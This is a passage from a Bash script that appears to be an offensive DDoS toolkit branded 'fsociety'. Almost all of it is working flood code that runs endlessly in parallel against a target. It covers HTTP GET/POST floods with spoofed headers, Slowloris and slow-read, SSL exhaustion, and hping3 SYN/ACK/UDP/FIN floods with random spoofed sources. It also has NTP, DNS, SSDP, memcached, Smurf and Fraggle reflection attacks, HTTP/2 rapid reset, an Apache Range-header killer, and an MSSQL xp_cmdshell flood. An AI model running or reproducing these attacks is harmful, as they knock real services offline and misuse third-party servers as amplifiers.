    local xff_pool=("127.0.0.1" "10.0.0.1" "192.168.1.1" "172.16.0.1" "8.8.8.8" "1.1.1.1")
    > "$log"
    echo -e "${GREEN}[✓] HTTP GET FLOOD — ${url} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local ua="${ua_list[$RANDOM % ${#ua_list[@]}]}"
            local xff="${xff_pool[$RANDOM % ${#xff_pool[@]}]}"
            local ref="https://www.google.com/search?q=$host"
            [[ $((RANDOM % 2)) -eq 0 ]] && ref="https://t.co/$host"
            local now=$(date '+%H:%M:%S')
            local code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 --max-time 10 \
                -A "$ua" -e "$ref" -H "X-Forwarded-For: $xff" \
                -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
                "$url" 2>/dev/null)
            local flag="${GREEN} ONLINE${NC}"
            [[ "$code" == "000" || -z "$code" ]] && flag="${RED} DOWN${NC}"
            [[ "$code" == "503" || "$code" == "502" || "$code" == "429" ]] && flag="${YELLOW} SLOW${NC}"
            [[ -n "$code" ]] && echo -e "[${now}] GET ${url} → ${code}${flag}" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] HTTP GET — ${threads} thread aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: HTTP POST FLOOD ──────────────────────────────────────
_run_http_post() {
    local proto="$1" host="$2" port="$3" path="$4" threads="$5"
    local url="${proto}://${host}:${port}${path}"
    local log="/tmp/fsociety_ddos_http_post.log"
    > "$log"
    echo -e "${GREEN}[✓] HTTP POST FLOOD — ${url} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local boundary="----WebKitFormBoundary${RANDOM}${RANDOM}"
            local body="--${boundary}\r\nContent-Disposition: form-data; name=\"data\"\r\n\r\n$(head -c $((RANDOM % 10000 + 1000)) /dev/urandom | base64 -w0 2>/dev/null)\r\n--${boundary}--"
            local now=$(date '+%H:%M:%S')
            local code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 --max-time 15 \
                -X POST -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
                -H "Content-Type: multipart/form-data; boundary=${boundary}" \
                -H "X-Forwarded-For: 10.0.0.$((RANDOM % 255))" \
                --data "$body" "$url" 2>/dev/null)
            local flag="${GREEN} ONLINE${NC}"
            [[ "$code" == "000" || -z "$code" ]] && flag="${RED} DOWN${NC}"
            [[ "$code" == "503" || "$code" == "502" || "$code" == "413" ]] && flag="${YELLOW} SLOW${NC}"
            [[ -n "$code" ]] && echo -e "[${now}] POST ${url} → ${code}${flag}" >> "$log"
            sleep 0.0$(($RANDOM % 5 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] HTTP POST — ${threads} thread aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: SLOWLORIS ────────────────────────────────────────────
_run_slowloris() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_slowloris.log"
    > "$log"
    echo -e "${GREEN}[✓] SLOWLORIS — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((c=1; c<=threads; c++)); do
        (
        while true; do
            exec 3<>/dev/tcp/"$host"/"$port" 2>/dev/null || { sleep 1; continue; }
            echo -e "GET / HTTP/1.1\r\nHost: $host\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\n" >&3
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SLOWLORIS — Connection ${c} ACTIVE" >> "$log"
            while true; do
                echo -e "X-a: $RANDOM\r" >&3 2>/dev/null || break
                sleep $((RANDOM % 10 + 5))
            done
            exec 3>&- 2>/dev/null
        done
        ) &
    done
    echo -e "${GREEN}[✓] SLOWLORIS — ${threads} koneksi lambat${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: SLOW READ ────────────────────────────────────────────
_run_slow_read() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_slow_read.log"
    > "$log"
    echo -e "${GREEN}[✓] SLOW READ — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((c=1; c<=threads; c++)); do
        (
        while true; do
            exec 3<>/dev/tcp/"$host"/"$port" 2>/dev/null || { sleep 1; continue; }
            echo -e "GET / HTTP/1.1\r\nHost: $host\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\n\r\n" >&3
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SLOW READ — Connected — reading 1 byte/s" >> "$log"
            while true; do
                dd bs=1 count=1 <&3 2>/dev/null || break
                sleep 1
            done
            exec 3>&- 2>/dev/null
        done
        ) &
    done
    echo -e "${GREEN}[✓] SLOW READ — ${threads} koneksi lambat baca${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: HASH DOS ─────────────────────────────────────────────
_run_hash_dos() {
    local proto="$1" host="$2" port="$3" path="$4" threads="$5"
    local url="${proto}://${host}:${port}${path}"
    local log="/tmp/fsociety_ddos_hash.log"
    > "$log"
    echo -e "${GREEN}[✓] HASH DOS — ${url} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            local params=""
            for ((i=0; i<100; i++)); do
                params+="p${i}=$(head -c 100 /dev/urandom | base64 -w0 2>/dev/null | tr -dc 'a-zA-Z' | head -c 50)&"
            done
            local code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 --max-time 10 \
                -A "Mozilla/5.0" "$url?$params" 2>/dev/null)
            local flag="${GREEN} ONLINE${NC}"
            [[ "$code" == "000" || -z "$code" ]] && flag="${RED} DOWN${NC}"
            [[ "$code" -ge 500 ]] && flag="${YELLOW} SLOW${NC}"
            [[ -n "$code" ]] && echo -e "[${now}] HASH ${url} → ${code}${flag}" >> "$log"
            sleep 0.0$(($RANDOM % 3))
        done
        ) &
    done
    echo -e "${GREEN}[✓] HASH DOS — ${threads} thread aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: SSL EXHAUST ──────────────────────────────────────────
_run_ssl_exhaust() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_ssl.log"
    > "$log"
    echo -e "${GREEN}[✓] SSL EXHAUST — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            {
                echo "" | openssl s_client -connect "${host}:${port}" -tlsextdebug 2>&1
            } > /dev/null 2>&1
            local ec=$?
            [[ $ec -eq 0 ]] && echo -e "[${now}] SSL — Handshake OK" >> "$log" \
                              || echo -e "[${now}] SSL — Handshake FAIL" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] SSL EXHAUST — ${threads} workers${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: SYN FLOOD ────────────────────────────────────────────
_run_syn_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_syn.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] SYN FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local sflag=""
            [[ $((RANDOM % 2)) -eq 0 ]] && sflag="--rand-source"
            sudo hping3 -S "$host" -p "$port" --flood -q $sflag 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SYN — Paket flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] SYN FLOOD — ${threads} wave aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: ACK FLOOD ────────────────────────────────────────────
_run_ack_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_ack.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] ACK FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -A "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] ACK — Packet flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] ACK FLOOD — ${threads} wave aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: RST FLOOD ────────────────────────────────────────────
_run_rst_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_rst.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] RST FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -R "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] RST — Packet flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] RST FLOOD — ${threads} wave aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: UDP FLOOD ────────────────────────────────────────────
_run_udp_flood() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_udp.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] UDP FLOOD — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local rport=$((RANDOM % 65535 + 1))
            sudo hping3 --udp "$host" -p "$rport" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 5 + 3))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] UDP — Flood port ${rport}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] UDP FLOOD — ${threads} wave random port${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: LAND ATTACK ──────────────────────────────────────────
_run_land_attack() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_land.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] LAND ATTACK — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -S "$host" -p "$port" -a "$host" --flood -q 2>/dev/null &
            sleep $((RANDOM % 8 + 3))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] LAND — Spoofed SYN ${host} → ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] LAND ATTACK — ${threads} spoofed SYN${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: ICMP FLOOD ───────────────────────────────────────────
_run_icmp_flood() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_icmp.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] ICMP FLOOD — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 --icmp "$host" --flood -q 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] ICMP — Ping flood ${host}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] ICMP FLOOD — ${threads} wave${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: NTP AMPLIFICATION ────────────────────────────────────
_run_ntp_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_ntp.log"
    local ntp_pool=("0.pool.ntp.org" "1.pool.ntp.org" "time.google.com" "time.windows.com" "pool.ntp.org")
    > "$log"
    echo -e "${GREEN}[✓] NTP AMP — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local ntp="${ntp_pool[$RANDOM % ${#ntp_pool[@]}]}"
            sudo hping3 --udp "$ntp" -p 123 --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 5 + 2))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] NTP AMP — Spoofed ${host} → ${ntp}:123" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] NTP AMP — ${threads} amplification queries${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: SNMP AMPLIFICATION ───────────────────────────────────
_run_snmp_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_snmp.log"
    > "$log"
    echo -e "${GREEN}[✓] SNMP AMP — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local snmp_ip="$(echo 192.168.$((RANDOM % 255)).$((RANDOM % 255)))"
            sudo hping3 --udp "$snmp_ip" -p 161 --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 5 + 2))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SNMP AMP — Spoofed ${host} → ${snmp_ip}:161" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] SNMP AMP — ${threads} amplification${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: SSDP AMPLIFICATION ───────────────────────────────────
_run_ssdp_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_ssdp.log"
    > "$log"
    echo -e "${GREEN}[✓] SSDP AMP — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local ssdp_ip="$(echo 10.$((RANDOM % 255)).$((RANDOM % 255)).$((RANDOM % 255)))"
            sudo hping3 --udp "$ssdp_ip" -p 1900 --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 5 + 2))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SSDP AMP — Spoofed ${host} → ${ssdp_ip}:1900" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] SSDP AMP — ${threads} amplification${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: HTTP/2 RAPID RESET ─────────────────────────────────
_run_h2_rapid_reset() {
    local host="$1" port="$2" path="$3" threads="$4"
    local log="/tmp/fsociety_ddos_h2.log"
    install_if_missing "nghttp2" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] HTTP/2 RAPID RESET — ${host}:${port}${path} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            nghttp "https://${host}:${port}${path}" --no-dep -n 100 2>/dev/null &
            local pid=$!
            sleep 0.1
            kill $pid 2>/dev/null
            echo -e "[${now}] H2 RAPID RESET — stream reset flood" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] HTTP/2 RAPID RESET — ${threads} workers${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: HTTP PIPELINE FLOOD ───────────────────────────────
_run_http_pipeline() {
    local host="$1" port="$2" path="$3" threads="$4"
    local log="/tmp/fsociety_ddos_pipeline.log"
    > "$log"
    echo -e "${GREEN}[✓] HTTP PIPELINE — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((c=1; c<=threads; c++)); do
        (
        while true; do
            exec 3<>/dev/tcp/"$host"/"$port" 2>/dev/null || { sleep 1; continue; }
            local now=$(date '+%H:%M:%S')
            local pipeline_req=""
            for ((p=0; p<50; p++)); do
                pipeline_req+="GET ${path} HTTP/1.1\r\nHost: ${host}\r\nConnection: keep-alive\r\n\r\n"
            done
            echo -e "$pipeline_req" >&3 2>/dev/null
            local resp=$(cat <&3 2>/dev/null | wc -l)
            echo -e "[${now}] PIPELINE — 50 requests dalam 1 koneksi — response ${resp} lines" >> "$log"
            exec 3>&- 2>/dev/null
            sleep 0.0$(($RANDOM % 5 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] HTTP PIPELINE — ${threads} pipeline connection${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: WEBSOCKET FLOOD ───────────────────────────────────
_run_websocket_flood() {
    local host="$1" port="$2" path="$3" threads="$4"
    local log="/tmp/fsociety_ddos_ws.log"
    install_if_missing "websocat" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] WEBSOCKET FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] WS — Connection flood ${host}:${port}" >> "$log"
            timeout 3 websocat "ws://${host}:${port}${path}" 2>/dev/null &
            sleep 1
            kill % 2>/dev/null
            sleep 0.0$(($RANDOM % 3))
        done
        ) &
    done
    echo -e "${GREEN}[✓] WEBSOCKET FLOOD — ${threads} WS connections${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: APACHE KILLER (Range header) ──────────────────────
_run_apache_killer() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_apache.log"
    > "$log"
    echo -e "${GREEN}[✓] APACHE KILLER — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            local ranges=""
            for ((r=0; r<100; r++)); do
                ranges+="$((RANDOM % 1000000))-$((RANDOM % 1000000 + 1000000)),"
            done
            local code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 --max-time 10 \
                -H "Range: bytes=$ranges" \
                "http://${host}:${port}/" 2>/dev/null)
            local flag="${GREEN} ONLINE${NC}"
            [[ "$code" == "000" || -z "$code" ]] && flag="${RED} DOWN${NC}"
            [[ -n "$code" ]] && echo -e "[${now}] APACHE KILLER — Range → ${code}${flag}" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] APACHE KILLER — ${threads} range header flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: XML-RPC FLOOD (WordPress pingback) ────────────────
_run_xmlrpc_flood() {
    local proto="$1" host="$2" port="$3" path="$4" threads="$5"
    local log="/tmp/fsociety_ddos_xmlrpc.log"
    > "$log"
    echo -e "${GREEN}[✓] XML-RPC FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    local xml_body='<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>http://'${host}'/dummy</string></value></param><param><value><string>http://'${host}'${path}</string></value></param></params></methodCall>'
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            local code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 --max-time 10 \
                -X POST -d "$xml_body" \
                -H "Content-Type: text/xml" \
                "${proto}://${host}:${port}${path}" 2>/dev/null)
            local flag="${GREEN} ONLINE${NC}"
            [[ "$code" == "000" || -z "$code" ]] && flag="${RED} DOWN${NC}"
            [[ -n "$code" ]] && echo -e "[${now}] XMLRPC — pingback → ${code}${flag}" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] XML-RPC FLOOD — ${threads} pingback flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L7: DNS FLOOD ─────────────────────────────────────────
_run_dns_flood() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_dns.log"
    install_if_missing "dnsutils" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] DNS FLOOD — ${host} — ${threads} thread${NC}" > "$log"
    local domains=("google.com" "facebook.com" "youtube.com" "twitter.com" "instagram.com" "linkedin.com" "github.com" "reddit.com" "amazon.com" "netflix.com")
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            local d="${domains[$RANDOM % ${#domains[@]}]}"
            dig "@${host}" "$d" ANY +short 2>/dev/null &
            host "$d" "$host" 2>/dev/null &
            echo -e "[${now}] DNS — Query ${d} via ${host}" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] DNS FLOOD — ${threads} DNS query flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: FIN FLOOD ──────────────────────────────────────────
_run_fin_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_fin.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] FIN FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -F "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] FIN — Packet flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] FIN FLOOD — ${threads} wave aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: PSH FLOOD ──────────────────────────────────────────
_run_psh_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_psh.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] PSH FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -P "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] PSH — Packet flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] PSH FLOOD — ${threads} wave aktif${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: TCP WINDOW ATTACK ─────────────────────────────────
_run_tcp_window() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_window.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] TCP WINDOW — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -W "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 10 + 5))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] TCP WINDOW — Attack ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] TCP WINDOW — ${threads} window attack${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: SOCKET FLOOD (Raw socket) ─────────────────────────
_run_socket_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_socket.log"
    > "$log"
    echo -e "${GREEN}[✓] SOCKET FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            exec 3<>/dev/tcp/"$host"/"$port" 2>/dev/null || { sleep 1; continue; }
            local now=$(date '+%H:%M:%S')
            local garbage=$(head -c $((RANDOM % 1024 + 64)) /dev/urandom | base64 2>/dev/null)
            echo -e "$garbage" >&3 2>/dev/null
            echo -e "[${now}] SOCKET — Raw data sent to ${host}:${port}" >> "$log"
            exec 3>&- 2>/dev/null
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] SOCKET FLOOD — ${threads} raw socket connections${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L4: MSSQL RCE FLOOD ───────────────────────────────────
_run_mssql_rce() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_mssql.log"
    > "$log"
    echo -e "${GREEN}[✓] MSSQL RCE — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((w=1; w<=threads; w++)); do
        (
        while true; do
            local now=$(date '+%H:%M:%S')
            exec 3<>/dev/tcp/"$host"/"$port" 2>/dev/null || { sleep 1; continue; }
            echo -e "exec xp_cmdshell 'ping 127.0.0.1 -n 1000'" >&3 2>/dev/null
            echo -e "[${now}] MSSQL — RCE packet sent to ${host}:${port}" >> "$log"
            exec 3>&- 2>/dev/null
            sleep 0.0$(($RANDOM % 5 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] MSSQL RCE — ${threads} flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: SMURF ATTACK ──────────────────────────────────────
_run_smurf_attack() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_smurf.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] SMURF ATTACK — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local broadcast="$(echo $host | awk -F. '{print $1"."$2"."$3".255"}')"
            sudo hping3 --icmp "$broadcast" --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 8 + 3))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] SMURF — ICMP broadcast spoof ${host} → ${broadcast}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] SMURF ATTACK — ${threads} ICMP broadcast flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: FRAGGLE (UDP chargen) ─────────────────────────────
_run_fraggle() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_fraggle.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] FRAGGLE — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local broadcast="$(echo $host | awk -F. '{print $1"."$2"."$3".255"}')"
            sudo hping3 --udp "$broadcast" -p 19 --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 8 + 3))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] FRAGGLE — UDP chargen spoof ${host} → ${broadcast}:19" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] FRAGGLE — ${threads} chargen flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: DNS AMPLIFICATION ─────────────────────────────────
_run_dns_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_dns_amp.log"
    install_if_missing "dnsutils" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] DNS AMP — ${host} — ${threads} thread${NC}" > "$log"
    local dns_servers=("8.8.8.8" "1.1.1.1" "9.9.9.9" "208.67.222.222" "8.8.4.4" "4.2.2.2" "64.6.64.6" "156.154.70.1")
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local ns="${dns_servers[$RANDOM % ${#dns_servers[@]}]}"
            dig ANY isc.org "@${ns}" +edns=0 +subnet="${host}" 2>/dev/null &
            echo -e "[$(date '+%H:%M:%S')] DNS AMP — Spoofed ${host} → ${ns}" >> "$log"
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] DNS AMP — ${threads} amplification queries${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: CHARGEN AMPLIFICATION ─────────────────────────────
_run_chargen_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_chargen.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] CHARGEN AMP — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local chargen_ip="$(echo $((RANDOM % 255 + 1)).$((RANDOM % 255)).$((RANDOM % 255)).$((RANDOM % 255)))"
            sudo hping3 --udp "$chargen_ip" -p 19 --flood -q -a "$host" 2>/dev/null &
            sleep $((RANDOM % 5 + 2))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] CHARGEN AMP — Spoofed ${host} → ${chargen_ip}:19" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] CHARGEN AMP — ${threads} amplification${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: MEMCACHED AMPLIFICATION ───────────────────────────
_run_memcached_amp() {
    local host="$1" threads="$2"
    local log="/tmp/fsociety_ddos_memcached.log"
    > "$log"
    echo -e "${GREEN}[✓] MEMCACHED AMP — ${host} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            local memc_ip="$(echo 10.$((RANDOM % 255)).$((RANDOM % 255)).$((RANDOM % 255)))"
            exec 3<>/dev/tcp/"$memc_ip"/11211 2>/dev/null && {
                echo -ne "stats\r\n" >&3
